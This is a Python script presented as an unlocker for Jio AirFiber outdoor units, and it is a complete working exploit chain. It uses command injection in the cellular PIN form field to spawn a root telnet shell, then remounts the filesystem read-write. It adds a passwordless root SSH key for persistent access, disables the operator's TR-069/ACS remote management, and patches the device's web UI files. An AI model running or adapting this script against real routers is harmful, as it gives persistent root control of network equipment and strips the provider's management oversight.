#!/usr/bin/env python3
"""
jio_odu_unlock.py - universal Jio AirFiber ODU unlocker.

One run, from the web admin password (or an existing QSESSIONID), does:

  1. PIN command injection  -> busybox telnetd :2323 -> root shell
     (POST /data/settings_cellular_pin_management.json  pin_code=0,1234$(...))
  2. real uid 0 + writable rootfs:
       setuidgid 0 mount -o remount,rw /
  3. SSH on port 22, passwordless:
       ssh set local enable 1 / oam set Device.X_RJIL_SON.SSH.LocalServiceEnable 1,
       ServicePort 22, X_RJIL_COM_Misc.Ssh 1, sshd.socket enabled,
       your public key in /home/root/.ssh/authorized_keys (+ /root/.ssh/...)
  4. ACS / TR-069 off:
       oam set Device.ManagementServer.EnableCWMP 0
       oam set Device.ManagementServer.PeriodicInformEnable 0
  5. Router mode:
       oam set Device.X_RJIL_Device_Settings.OperatingMode.Mode Router
  6. Web UI unlock (patches /usr/www_Jio/jioJs, original -> .bak):
       - shows the hidden TechHd (ACS settings) page
       - enables the DHCP Server / PMIPv6 / IPSec / OpenVPN pages
       - shows the EoGRE page in Router mode
  7. apply + oam save + sync + reboot

Every step is best-effort: it prints [ok] / [!] and continues, so a model that
lacks a parameter only misses that one item.

Only the Python 3 standard library is required.

Examples:
  python3 jio_odu_unlock.py --password 'web-admin-password'
  python3 jio_odu_unlock.py --cookie <QSESSIONID>
  python3 jio_odu_unlock.py --password '...' --no-reboot
  python3 jio_odu_unlock.py --host 127.0.0.1 --port 8083 --host-header 192.168.2.66 \
          --telnet-host 127.0.0.1 --telnet-port 2323 --cookie <QSESSIONID>
"""
import argparse
import base64
import hashlib
import hmac
import http.client
import json
import os
import re
import socket
import ssl
import subprocess
import sys
import time
import urllib.parse

PIN_CMD_LIMIT = 79
CLI = "/usr/bin/sercomm_cli"
JSDIR = "/usr/www_Jio/jioJs"


# --------------------------------------------------------------------------- #
# ODU web client (same login / injection as odu_pin_rce.py)
# --------------------------------------------------------------------------- #
class OduClient:
    def __init__(self, host="192.168.225.1", port=443, host_header=None,
                 user="Admin", password=None, cookie=None, timeout=30):
        self.host = host
        self.port = port
        self.host_header = host_header or host
        self.user = user
        self.password = password
        self.cookie = cookie
        self.timeout = timeout
        self.ctx = ssl._create_unverified_context()

    def _request(self, method, path, body=None, ctype=None, timeout=None):
        conn = http.client.HTTPSConnection(self.host, self.port,
                                           context=self.ctx,
                                           timeout=timeout or self.timeout)
        headers = {"Host": self.host_header, "Accept": "application/json"}
        if self.cookie:
            headers["Cookie"] = "QSESSIONID=" + self.cookie
        if ctype:
            headers["Content-Type"] = ctype
        conn.request(method, path, body=body, headers=headers)
        resp = conn.getresponse()
        data = resp.read()
        setc = resp.getheader("Set-Cookie") or ""
        conn.close()
        return resp.status, data, setc

    def get_json(self, path):
        return self._request("GET", path + "?_=%d" % int(time.time() * 1000))

    def post_form(self, path, fields, timeout=120):
        body = urllib.parse.urlencode(fields)
        return self._request("POST", path + "?_=%d" % int(time.time() * 1000),
                             body, "application/x-www-form-urlencoded",
                             timeout=timeout)

    @staticmethod
    def _hmac_hex(key, msg):
        return hmac.new(key.encode(), msg.encode(), hashlib.sha256).hexdigest()

    def login(self):
        h1 = self._hmac_hex("$1$SERCOMM$", self.password)
        login_pwd = base64.b64encode(self._hmac_hex("0123456789", h1).encode()).decode()
        fields = {
            "LoginName": self.user, "LoginPWD": login_pwd,
            "remember_pwd": "0", "loginResetPassword": "0",
            "without_password": "0", "remember_choice": "0",
            "loginUserResetToDefault": "0", "loginUserChkLoginTimeout": "0",
            "logout": "0",
        }
        last = None
        for body, ctype in ((json.dumps(fields), "application/json"),
                            (urllib.parse.urlencode(fields),
                             "application/x-www-form-urlencoded")):
            st, data, setc = self._request("POST", "/data/login.json", body, ctype)
            m = re.search(r"QSESSIONID=([0-9a-fA-F]{32})", setc or "")
            if m:
                self.cookie = m.group(1)
                return self.cookie
            last = (st, data[:120])
        raise SystemExit("[-] web login failed: %r\n"
                         "    (log in via the browser and pass --cookie <QSESSIONID>)" % (last,))

    def ensure_session(self):
        if not self.cookie:
            if not self.password:
                raise SystemExit("need --password or --cookie")
            self.login()

    def inject(self, cmd):
        self.ensure_session()
        pin = "0,1234$(%s)" % cmd
        if len(pin) > PIN_CMD_LIMIT:
            raise ValueError("pin_code too long (%d > %d)" % (len(pin), PIN_CMD_LIMIT))
        st, data, _ = self.post_form(
            "/data/settings_cellular_pin_management.json",
            {"pin_status": "0", "pin_code": pin})
        if st != 200:
            raise RuntimeError("inject HTTP %s: %r" % (st, data[:120]))
        return data

    def start_telnet(self, port=2323):
        return self.inject("busybox telnetd -l /bin/sh -p %d >/tmp/tl.log 2>&1 &" % port)


# --------------------------------------------------------------------------- #
# Telnet helper
# --------------------------------------------------------------------------- #
def strip_telnet(data):
    out = bytearray()
    i, n = 0, len(data)
    while i < n:
        b = data[i]
        if b == 0xFF and i + 1 < n:
            c = data[i + 1]
            if c == 0xFA:
                j = data.find(b"\xff\xf0", i + 2)
                i = j + 2 if j != -1 else n
            elif c in (0xFB, 0xFC, 0xFD, 0xFE) and i + 2 < n:
                i += 3
            else:
                i += 2
            continue
        out.append(b)
        i += 1
    return bytes(out)


def wait_port(host, port, timeout=10.0):
    end = time.time() + timeout
    while time.time() < end:
        try:
            s = socket.create_connection((host, port), timeout=1.0)
            s.close()
            return True
        except OSError:
            time.sleep(0.4)
    return False


class TelnetShell:
    def __init__(self, host, port=2323, timeout=10.0):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(0.6)
        self.buf = b""
        self._read_until_quiet(0.5)

    def _recv_once(self):
        try:
            d = self.sock.recv(4096)
            if not d:
                raise ConnectionError("telnet closed")
            self.buf += strip_telnet(d)
            return True
        except socket.timeout:
            return False

    def _read_until_quiet(self, quiet=0.4):
        last = time.time()
        while time.time() - last < max(quiet, 0.1):
            if self._recv_once():
                last = time.time()
            elif time.time() - last >= quiet:
                break

    def run(self, cmd):
        self.sock.sendall(cmd.encode() + b"\n")
        time.sleep(0.25)
        self._read_until_quiet(0.6)
        out, self.buf = self.buf, b""
        text = out.decode("utf-8", "replace")
        text = text.replace(cmd, "", 1).rstrip()
        text = re.sub(r"[\r\n]*[^\r\n]*#\s*$", "", text).rstrip()
        return text

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def get_shell(client, telnet_host, telnet_port):
    if not wait_port(telnet_host, telnet_port, timeout=2.0):
        print("[*] starting telnetd via PIN injection")
        client.start_telnet(telnet_port)
        if not wait_port(telnet_host, telnet_port, timeout=15.0):
            raise SystemExit("[-] telnet %s:%d did not open" % (telnet_host, telnet_port))
    print("[*] telnet %s:%d" % (telnet_host, telnet_port))
    return TelnetShell(telnet_host, telnet_port)


# --------------------------------------------------------------------------- #
# helpers
# --------------------------------------------------------------------------- #
def pick_pubkey(pubkey_path=None, key_out=None):
    if pubkey_path:
        text = open(os.path.expanduser(pubkey_path)).read().strip()
        priv = pubkey_path[:-4] if pubkey_path.endswith(".pub") else pubkey_path
        return text, priv
    for cand in ("~/.ssh/id_ed25519.pub", "~/.ssh/id_rsa.pub"):
        cand = os.path.expanduser(cand)
        if os.path.exists(cand):
            return open(cand).read().strip(), cand[:-4]
    priv = os.path.expanduser(key_out or "~/.ssh/odu_key")
    if not os.path.exists(priv):
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", priv], check=True)
    return open(priv + ".pub").read().strip(), priv


def cli(sh, args):
    return sh.run("%s -e '%s'" % (CLI, args)).strip()


def ok(res, needle="ok"):
    return needle.lower() in (res or "").lower()


# --------------------------------------------------------------------------- #
# steps
# --------------------------------------------------------------------------- #
def step_root(sh):
    o = sh.run("setuidgid 0 id").strip()
    if "uid=0(root)" not in o:
        raise SystemExit("[-] could not get uid 0: %s" % o)
    print("[ok] root: " + o)
    r = sh.run("setuidgid 0 mount -o remount,rw /; echo rc=$?; grep ' / ' /proc/mounts | head -1")
    print("[ok] remount rw: " + " | ".join(x.strip() for x in r.splitlines() if x.strip()))


def step_ssh(sh, pubkey, ssh_port=22):
    print("[*] SSH: enabling service on port %d" % ssh_port)
    print("    ssh set local enable ->", cli(sh, "ssh set local enable 1"))
    pairs = [
        ("Device.X_RJIL_SON.SSH.LocalServiceEnable", "1"),
        ("Device.X_RJIL_SON.SSH.RemoteServiceEnable", "0"),
        ("Device.X_RJIL_SON.SSH.ServicePort", str(ssh_port)),
        ("Device.X_RJIL_COM_Misc.Ssh", "1"),
    ]
    for k, v in pairs:
        print("    oam set %s %s -> %s" % (k, v, cli(sh, "oam set %s %s" % (k, v))))

    sh.run("grep -q '^PermitRootLogin' /etc/ssh/sshd_config || "
           "echo 'PermitRootLogin yes' >> /etc/ssh/sshd_config")
    sh.run("grep -q '^PubkeyAuthentication' /etc/ssh/sshd_config || "
           "echo 'PubkeyAuthentication yes' >> /etc/ssh/sshd_config")

    pk = pubkey.strip()
    for h in ("/home/root", "/root"):
        cmd = ("setuidgid 0 mkdir -p %s/.ssh; "
               "grep -qF '%s' %s/.ssh/authorized_keys 2>/dev/null || "
               "echo '%s' >> %s/.ssh/authorized_keys; "
               "setuidgid 0 chmod 700 %s/.ssh; "
               "setuidgid 0 chmod 600 %s/.ssh/authorized_keys; "
               "setuidgid 0 chown -R 0:0 %s/.ssh") % (h, pk, h, pk, h, h, h, h)
        sh.run(cmd)
    sh.run("systemctl enable sshd.socket >/dev/null 2>&1; "
           "systemctl start sshd.socket >/dev/null 2>&1; true")
    print("[ok] SSH: key installed for root (%s)" % pubkey.split()[0][:16])


def step_acs(sh):
    print("[*] ACS / TR-069: off")
    for k in ("Device.ManagementServer.EnableCWMP",
              "Device.ManagementServer.PeriodicInformEnable"):
        print("    oam set %s 0 -> %s" % (k, cli(sh, "oam set %s 0" % k)))


def step_router(sh):
    print("[*] Operating mode: Router")
    print("    oam set Device.X_RJIL_Device_Settings.OperatingMode.Mode Router ->",
          cli(sh, "oam set Device.X_RJIL_Device_Settings.OperatingMode.Mode Router"))


def step_webui(sh):
    print("[*] Web UI unlock (patches %s)" % JSDIR)
    # build_type=debug -> the SPA leaves disable_gui=0 (all fields editable).
    # perf -> disable_gui=1 -> every setting is greyed out and cannot be saved.
    sh.run("echo debug > /usr/etc/versions/build_type; cat /usr/etc/versions/build_type")
    sh.run("cd %s && ([ -f router.js.bak ] || cp router.js router.js.bak) && "
           "([ -f views.js.bak ] || cp views.js views.js.bak) && "
           "([ -f models.js.bak ] || cp models.js models.js.bak)" % JSDIR)
    # no-SIM popup: it blocks the whole UI when the ODU has no SIM inserted
    sh.run("cd %s && sed -i \"s|return this.get('umts_pin_status') != \\\"No SIM\\\";|"
           "return true;|\" models.js" % JSDIR)
    sh.run("cd %s && sed -i \"s|return this.get('umts_pin_status') != \\\"Invalid SIM\\\";|"
           "return true;|\" models.js" % JSDIR)
    # unhide TechHd (ACS settings page)
    sh.run("cd %s && sed -i \"s|{ name: 'TechHd', path: 'TechHd', langid: \\\"\\\", "
           "hide: true,|{ name: 'TechHd', path: 'TechHd', langid: \\\"\\\", hide: false,|\" "
           "router.js" % JSDIR)
    # enable the commented route pages (ALG is skipped: its view breaks the SPA)
    for n in ("DhcpServer", "PmipV6", "Ipsec", "Openvpn"):
        sh.run("cd %s && sed -i \"s|^//.*{ name: 'jio%sSettings'|"
               "{ name: 'jio%sSettings'|\" router.js" % (JSDIR, n, n))
    # show EoGRE page in Router mode
    sh.run("cd %s && sed -i \"s|if(val.name === \\\"jioEogreSettings\\\"){|"
           "if(false){|\" views.js" % JSDIR)
    r = sh.run("cd %s && grep -c 'hide: false, meta: { requiresAuthLevel' router.js; "
               "grep -c 'if(false)' views.js; "
               "grep -c 'return true;' models.js; md5sum router.js views.js models.js" % JSDIR)
    print("[ok] web ui files: " + " | ".join(x.strip() for x in r.splitlines() if x.strip()))


def step_apply(sh):
    print("[*] apply + save")
    print("    apply ->", cli(sh, "apply"))
    time.sleep(2)
    saved = False
    for _ in range(4):
        o = cli(sh, "oam save")
        if "ok" in o.lower():
            saved = True
            break
        time.sleep(1.5)
    print("    oam save ->", "ok." if saved else "FAILED (retry manually)")
    for k in ("Device.ManagementServer.EnableCWMP",
              "Device.X_RJIL_SON.SSH.LocalServiceEnable",
              "Device.X_RJIL_Device_Settings.OperatingMode.Mode"):
        print("    %s" % cli(sh, "oam get %s" % k))


def step_finish(sh, reboot=True):
    sh.run("sync; setuidgid 0 mount -o remount,ro / 2>/dev/null; true")
    print("[ok] synced")
    if reboot:
        print("[*] rebooting ODU")
        try:
            sh.run("%s -e 'reboot' &" % CLI)
        except Exception:
            pass


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #
def main(argv=None):
    ap = argparse.ArgumentParser(
        description="Universal Jio AirFiber ODU unlocker: passwordless SSH + ACS off "
                    "+ Router mode + full web UI")
    ap.add_argument("--host", default="192.168.225.1", help="ODU HTTPS host")
    ap.add_argument("--port", type=int, default=443, help="ODU HTTPS port")
    ap.add_argument("--host-header", default=None, help="Host header (tunnel/proxy)")
    ap.add_argument("--user", default="Admin")
    ap.add_argument("--password", default=None, help="web admin password")
    ap.add_argument("--cookie", default=None, help="existing QSESSIONID")
    ap.add_argument("--telnet-host", default=None)
    ap.add_argument("--telnet-port", type=int, default=2323)
    ap.add_argument("--ssh-port", type=int, default=22)
    ap.add_argument("--pubkey", default=None, help="public key file (default ~/.ssh/id_ed25519.pub "
                                                   "or id_rsa.pub, else ~/.ssh/odu_key)")
    ap.add_argument("--key-out", default=None, help="where to create the key if auto-generating")
    ap.add_argument("--no-ssh", action="store_true", help="skip SSH setup")
    ap.add_argument("--no-acs", action="store_true", help="skip ACS off")
    ap.add_argument("--no-router", action="store_true", help="skip Router mode")
    ap.add_argument("--no-webui", action="store_true", help="skip web UI unlock")
    ap.add_argument("--no-reboot", action="store_true", help="do not reboot at the end")
    args = ap.parse_args(argv)

    client = OduClient(args.host, args.port, args.host_header,
                       args.user, args.password, args.cookie)
    telnet_host = args.telnet_host or args.host

    pubkey = priv = None
    if not args.no_ssh:
        pubkey, priv = pick_pubkey(args.pubkey, args.key_out)

    sh = get_shell(client, telnet_host, args.telnet_port)
    try:
        step_root(sh)
        if not args.no_ssh:
            step_ssh(sh, pubkey, args.ssh_port)
        if not args.no_acs:
            step_acs(sh)
        if not args.no_router:
            step_router(sh)
        if not args.no_webui:
            step_webui(sh)
        step_apply(sh)
        step_finish(sh, reboot=not args.no_reboot)
    finally:
        sh.close()

    print("\n=== done ===")
    if not args.no_ssh and priv:
        print("SSH (after reboot): ssh -i %s root@%s -p %d"
              % (priv, args.host, args.ssh_port))
    print("Web UI: reload the page (Ctrl-F5) — hidden pages are now in the menu")
    return 0


if __name__ == "__main__":
    sys.exit(main())
